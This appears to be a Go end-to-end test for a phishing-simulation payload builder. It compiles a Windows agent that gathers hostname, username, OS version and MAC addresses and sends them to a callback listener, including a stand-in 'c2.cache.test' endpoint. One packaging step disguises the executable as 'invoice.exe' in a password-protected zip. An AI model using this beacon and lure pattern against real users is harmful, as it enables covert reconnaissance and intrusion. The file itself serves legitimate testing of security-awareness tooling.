package build_test

import (
	"context"
	"encoding/json"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"testing"
	"time"

	"phishguard/internal/crypto"
	"phishguard/internal/payload/build"
	"phishguard/internal/payload/model"
	"phishguard/internal/store/sqlite"
	"phishguard/internal/telemetry"
)

func freeTCPPort(t *testing.T) int {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	port := ln.Addr().(*net.TCPAddr).Port
	_ = ln.Close()
	return port
}

func findBuildRecordByID(t *testing.T, ctx context.Context, st *sqlite.Store, buildID string) model.BuildRecord {
	t.Helper()
	recs, _, err := st.ListBuildRecords(ctx, "", "", "", 1, 200)
	if err != nil {
		t.Fatalf("list build records: %v", err)
	}
	for _, r := range recs {
		if r.ID == buildID {
			return r
		}
	}
	t.Fatalf("build record %s not found", buildID)
	return model.BuildRecord{}
}

func requireBuildZeroCompile(t *testing.T, ctx context.Context, st *sqlite.Store, buildID, label string) {
	t.Helper()
	rec := findBuildRecordByID(t, ctx, st, buildID)
	var timings map[string]int64
	if err := json.Unmarshal([]byte(rec.StageTimingsJSON), &timings); err != nil {
		t.Fatalf("%s: decode stage timings %q: %v", label, rec.StageTimingsJSON, err)
	}
	if got, ok := timings["compile_ms"]; !ok || got != 0 {
		t.Fatalf("%s: compile_ms = %d (present=%v), want 0; timings=%v hit=%s", label, got, ok, timings, rec.HitTier)
	}
	if rec.HitTier != "L1" {
		t.Fatalf("%s: hit tier = %q, want L1", label, rec.HitTier)
	}
}

func TestGeneratedAgentCallbackEndToEndAndCacheTiers(t *testing.T) {
	if runtime.GOOS != "windows" {
		t.Skip("generated PE callback test only runs on Windows")
	}
	if testing.Short() {
		t.Skip("skipping C++ compile + execution in -short mode")
	}
	ctx := context.Background()
	db, err := sqlite.OpenSQLiteAndMigrate(ctx, filepath.Join(t.TempDir(), "e2e.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	st := sqlite.New(db)
	kr, err := crypto.EnsureBeaconKeyring(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	port := freeTCPPort(t)
	listener, err := st.CreateListener(ctx, model.Listener{Name: "e2e", BindAddr: "127.0.0.1", CallbackHost: "127.0.0.1", Port: port})
	if err != nil {
		t.Fatal(err)
	}

	const e2eBehaviorSource = `#include "agent_runtime.h"
int main() {
    if (!agentrt::load_config()) return 11;
    const agentrt::ConfigPayload& cfg = agentrt::config();
    if (cfg.expires_at > 0 && (long long)time(NULL) > cfg.expires_at) return 0;
    agentrt::Sink sink;
    agentrt::Record id; id.module = "id"; id.type = "system.identity";
    id.fields.push_back(agentrt::str_field("hostname", agentrt::get_hostname()));
    id.fields.push_back(agentrt::str_field("username", agentrt::get_username()));
    sink.emit(id);
    agentrt::Record os; os.module = "os"; os.type = "system.os";
    os.fields.push_back(agentrt::str_field("os_version", agentrt::get_os_version()));
    sink.emit(os);
    agentrt::Record net; net.module = "net"; net.type = "system.network";
    net.fields.push_back(agentrt::str_field("mac_addresses", agentrt::get_mac_addresses()));
    sink.emit(net);
    return agentrt::send_events_frame(cfg.payload_id, agentrt::records_json(sink.records)) ? 0 : 1;
}
`
	behavior := model.BehaviorProfile{SchemaVersion: 1, CustomSource: e2eBehaviorSource}
	bJSON, _ := json.Marshal(behavior)
	apRec, err := st.CreateProfile(ctx, model.KindBehavior, model.ProfileRecord{Name: "e2e-behavior", ConfigJSON: string(bJSON), SchemaVersion: 1}, "", "")
	if err != nil {
		t.Fatal(err)
	}
	packaging := model.PackagingProfile{
		SchemaVersion: 1,
		Delivery: model.DeliveryProfileConfig{
			SchemaVersion: 1, Entry: "exe",
			Nodes: []model.DeliveryNode{{ID: "exe", Type: "executable", Filename: "agent.exe"}},
		},
	}
	pJSON, _ := json.Marshal(packaging)
	dpRec, err := st.CreateProfile(ctx, model.KindPackaging, model.ProfileRecord{Name: "e2e-packaging", ConfigJSON: string(pJSON), SchemaVersion: 1}, "", "")
	if err != nil {
		t.Fatal(err)
	}
	recipe, err := st.CreateRecipe(ctx, model.BuildRecipe{
		Name: "e2e-recipe", Arch: model.ArchX64,
		Refs: model.RecipeRefs{
			Behavior:  model.ResourceRef{ID: apRec.ID, Revision: 1, Pin: "pinned"},
			Packaging: model.ResourceRef{ID: dpRec.ID, Revision: 1, Pin: "pinned"},
			Transport: &model.ResourceRef{ID: model.BuiltinTransportRawID, Revision: 1, Pin: "pinned"},
		},
		Endpoint:   model.EndpointBinding{ListenerID: listener.ID},
		OutputName: "agent.exe",
	}, "", "")
	if err != nil {
		t.Fatal(err)
	}

	evidenceDir := t.TempDir()
	bsvc := build.New(st, kr, build.NewCompiler(), nil)
	bsvc.SetCacheDir(t.TempDir())
	res, err := bsvc.Build(ctx, build.BuildRequest{RecipeID: recipe.ID, TargetLabel: "e2e@example.test"})
	if err != nil {
		t.Fatalf("build: %v", err)
	}
	if res.HitTier != "none" {
		t.Fatalf("first build hit tier = %q, want none", res.HitTier)
	}
	res2, err := bsvc.Build(ctx, build.BuildRequest{RecipeID: recipe.ID, TargetLabel: "e2e2@example.test"})
	if err != nil {
		t.Fatalf("second build: %v", err)
	}
	if res2.HitTier != "L1" {
		t.Fatalf("second build hit tier = %q, want L1 (compile_ms should be 0)", res2.HitTier)
	}
	if res2.PayloadID == res.PayloadID {
		t.Fatal("second build reused payload id")
	}
	requireBuildZeroCompile(t, ctx, st, res2.BuildID, "identical rebuild")

	// Behavior source changes require a fresh L0 compile; transport, endpoint,
	// key id and packaging mutations stay on the L1 cache path (compile_ms == 0).
	behaviorV2 := behavior
	behaviorV2.CustomSource = e2eBehaviorSource + "// v2\n"
	b2JSON, _ := json.Marshal(behaviorV2)
	curBehavior, err := st.GetProfile(ctx, model.KindBehavior, apRec.ID)
	if err != nil {
		t.Fatal(err)
	}
	curBehavior.ConfigJSON = string(b2JSON)
	apRec2, err := st.UpdateProfile(ctx, model.KindBehavior, curBehavior, curBehavior.Revision, "behavior mutation", "test")
	if err != nil {
		t.Fatalf("update behavior: %v", err)
	}
	curRecipe, err := st.GetRecipe(ctx, recipe.ID)
	if err != nil {
		t.Fatal(err)
	}
	curRecipe.Refs.Behavior.Revision = apRec2.Revision
	curRecipe, err = st.UpdateRecipe(ctx, curRecipe, curRecipe.Revision, "pin new behavior", "test")
	if err != nil {
		t.Fatalf("update recipe for behavior: %v", err)
	}
	resBeh, err := bsvc.Build(ctx, build.BuildRequest{RecipeID: recipe.ID, TargetLabel: "cache-behavior"})
	if err != nil {
		t.Fatalf("build after behavior change: %v", err)
	}
	if resBeh.HitTier != "none" {
		t.Fatalf("behavior source change should recompile at L0, got hit tier %q", resBeh.HitTier)
	}

	rawRec, err := st.GetProfile(ctx, model.KindTransport, model.BuiltinTransportRawID)
	if err != nil {
		t.Fatal(err)
	}
	var tp model.TransportProfile
	if err := json.Unmarshal([]byte(rawRec.ConfigJSON), &tp); err != nil {
		t.Fatal(err)
	}
	tp.Path = "/api/v1/telemetry-alt"
	tp.UserAgent = "PHISHGUARD-Cache-Test/4.0"
	tpJSON, _ := json.Marshal(tp)
	tpRec, err := st.CreateProfile(ctx, model.KindTransport, model.ProfileRecord{Name: "cache-transport", ConfigJSON: string(tpJSON), SchemaVersion: 1}, "", "test")
	if err != nil {
		t.Fatalf("create transport: %v", err)
	}
	curRecipe.Refs.Transport = &model.ResourceRef{ID: tpRec.ID, Revision: tpRec.Revision, Pin: "pinned"}
	curRecipe, err = st.UpdateRecipe(ctx, curRecipe, curRecipe.Revision, "new transport", "test")
	if err != nil {
		t.Fatalf("update recipe for transport: %v", err)
	}
	resTr, err := bsvc.Build(ctx, build.BuildRequest{RecipeID: recipe.ID, TargetLabel: "cache-transport"})
	if err != nil {
		t.Fatalf("build after transport change: %v", err)
	}
	requireBuildZeroCompile(t, ctx, st, resTr.BuildID, "TransportProfile change")

	curRecipe.Endpoint = model.EndpointBinding{CallbackHost: "c2.cache.test", CallbackPort: 8443}
	curRecipe, err = st.UpdateRecipe(ctx, curRecipe, curRecipe.Revision, "endpoint override", "test")
	if err != nil {
		t.Fatalf("update recipe for endpoint: %v", err)
	}
	resEp, err := bsvc.Build(ctx, build.BuildRequest{RecipeID: recipe.ID, TargetLabel: "cache-endpoint"})
	if err != nil {
		t.Fatalf("build after endpoint change: %v", err)
	}
	requireBuildZeroCompile(t, ctx, st, resEp.BuildID, "Endpoint change")
	if resEp.ServerHost != "c2.cache.test" || resEp.ServerPort != 8443 {
		t.Fatalf("endpoint change not reflected: %s:%d", resEp.ServerHost, resEp.ServerPort)
	}

	newKeyID, err := kr.RotateKey()
	if err != nil {
		t.Fatalf("rotate key: %v", err)
	}
	resKey, err := bsvc.Build(ctx, build.BuildRequest{RecipeID: recipe.ID, TargetLabel: "cache-key"})
	if err != nil {
		t.Fatalf("build after key rotation: %v", err)
	}
	requireBuildZeroCompile(t, ctx, st, resKey.BuildID, "KeyID rotation")
	if resKey.KeyID != newKeyID {
		t.Fatalf("rotated key not used: got %s want %s", resKey.KeyID, newKeyID)
	}

	pkg2 := packaging
	pkg2.Delivery.Nodes = []model.DeliveryNode{
		{ID: "exe", Type: "executable", Directory: "docs", Filename: "invoice.exe"},
		{ID: "readme", Type: "text", Filename: "readme.txt", Content: "target {{target_label}}"},
	}
	pkg2.Delivery.Container = &model.DeliveryContainer{Type: "zip", Filename: "bundle.zip", Encryption: "aes256", PasswordMode: "fixed", Password: "CachePass123!"}
	pkg2JSON, _ := json.Marshal(pkg2)
	curPkg, err := st.GetProfile(ctx, model.KindPackaging, dpRec.ID)
	if err != nil {
		t.Fatal(err)
	}
	curPkg.ConfigJSON = string(pkg2JSON)
	dpRec2, err := st.UpdateProfile(ctx, model.KindPackaging, curPkg, curPkg.Revision, "delivery tree/password mutation", "test")
	if err != nil {
		t.Fatalf("update packaging: %v", err)
	}
	curRecipe.Refs.Packaging.Revision = dpRec2.Revision
	curRecipe, err = st.UpdateRecipe(ctx, curRecipe, curRecipe.Revision, "pin new packaging", "test")
	if err != nil {
		t.Fatalf("update recipe for packaging: %v", err)
	}
	resPkg, err := bsvc.Build(ctx, build.BuildRequest{RecipeID: recipe.ID, TargetLabel: "cache-packaging"})
	if err != nil {
		t.Fatalf("build after delivery tree/password change: %v", err)
	}
	requireBuildZeroCompile(t, ctx, st, resPkg.BuildID, "Delivery tree/password change")
	if resPkg.Password != "CachePass123!" || resPkg.OutputKind != "zip" {
		t.Fatalf("delivery change not applied: kind=%s password=%q", resPkg.OutputKind, resPkg.Password)
	}

	// Changing PE appearance metadata (strip_manifest) must miss L1 and repackage
	// from the warm L0 base while compile_ms stays 0 (packaging time is tracked
	// separately as l1_package_ms).
	pkg3 := pkg2
	pkg3.Metadata.StripManifest = true
	pkg3JSON, _ := json.Marshal(pkg3)
	curPkg, err = st.GetProfile(ctx, model.KindPackaging, dpRec.ID)
	if err != nil {
		t.Fatal(err)
	}
	curPkg.ConfigJSON = string(pkg3JSON)
	dpRec3, err := st.UpdateProfile(ctx, model.KindPackaging, curPkg, curPkg.Revision, "metadata mutation", "test")
	if err != nil {
		t.Fatalf("update packaging metadata: %v", err)
	}
	curRecipe.Refs.Packaging.Revision = dpRec3.Revision
	curRecipe, err = st.UpdateRecipe(ctx, curRecipe, curRecipe.Revision, "pin metadata packaging", "test")
	if err != nil {
		t.Fatalf("update recipe for metadata packaging: %v", err)
	}
	resL0, err := bsvc.Build(ctx, build.BuildRequest{RecipeID: recipe.ID, TargetLabel: "cache-l0-repack"})
	if err != nil {
		t.Fatalf("build after L1 metadata change: %v", err)
	}
	if resL0.HitTier != "L0" {
		t.Fatalf("metadata-only change should hit L0 (repackage only): hit=%q", resL0.HitTier)
	}
	recL0 := findBuildRecordByID(t, ctx, st, resL0.BuildID)
	var l0Timings map[string]int64
	if err := json.Unmarshal([]byte(recL0.StageTimingsJSON), &l0Timings); err != nil {
		t.Fatalf("decode L0 stage timings: %v", err)
	}
	if l0Timings["compile_ms"] != 0 {
		t.Fatalf("L0 repackage polluted compile_ms: %v", l0Timings)
	}
	if _, ok := l0Timings["l1_package_ms"]; !ok {
		t.Fatalf("L0 repackage did not record l1_package_ms: %v", l0Timings)
	}

	svc := telemetry.New(st, evidenceDir)
	svc.SetKeyring(kr)
	if err := svc.StartListener(ctx, listener.ID); err != nil {
		t.Fatal(err)
	}
	defer svc.Close()

	exePath := filepath.Join(t.TempDir(), res.Filename)
	if err := os.WriteFile(exePath, res.Data, 0o700); err != nil {
		t.Fatal(err)
	}
	dbgPath := filepath.Join(t.TempDir(), "agent_debug.log")
	runCtx, cancel := context.WithTimeout(ctx, 30*time.Second)
	defer cancel()
	cmd := exec.CommandContext(runCtx, exePath)
	cmd.Env = append(os.Environ(), "AGENTRT_DEBUG="+dbgPath)
	out, runErr := cmd.CombinedOutput()
	if runErr != nil {
		dbg, _ := os.ReadFile(dbgPath)
		t.Fatalf("run generated agent: %v (%s) debug=%s", runErr, string(out), string(dbg))
	}

	deadline := time.Now().Add(10 * time.Second)
	var hostCount int
	for time.Now().Before(deadline) {
		_, total, qerr := st.QueryHosts(ctx, telemetry.HostQuery{Page: 1, PageSize: 20, Search: "e2e"})
		if qerr == nil && total > 0 {
			hostCount = total
			break
		}
		time.Sleep(150 * time.Millisecond)
	}
	if hostCount == 0 {
		dbg, _ := os.ReadFile(dbgPath)
		_, allTotal, _ := st.QueryHosts(ctx, telemetry.HostQuery{Page: 1, PageSize: 20})
		t.Fatalf("generated agent did not deliver a callback (all hosts=%d debug=%s)", allTotal, string(dbg))
	}
	obs, err := st.ListObservationsByPayload(ctx, res.PayloadID)
	if err != nil || len(obs) == 0 {
		t.Fatalf("no observations: %v", err)
	}
	hosts, _, _ := st.QueryHosts(ctx, telemetry.HostQuery{Page: 1, PageSize: 20})
	if len(hosts) == 0 || hosts[0].Hostname == "" || hosts[0].Hostname == "Unknown" {
		t.Fatalf("host canonical fields missing: %+v", hosts)
	}
	foundIdentity := false
	for _, o := range obs {
		if o.ModuleType == "system.identity" && o.DataJSON != "" {
			foundIdentity = true
		}
	}
	if !foundIdentity {
		t.Fatalf("identity observation missing: %+v", obs)
	}
}
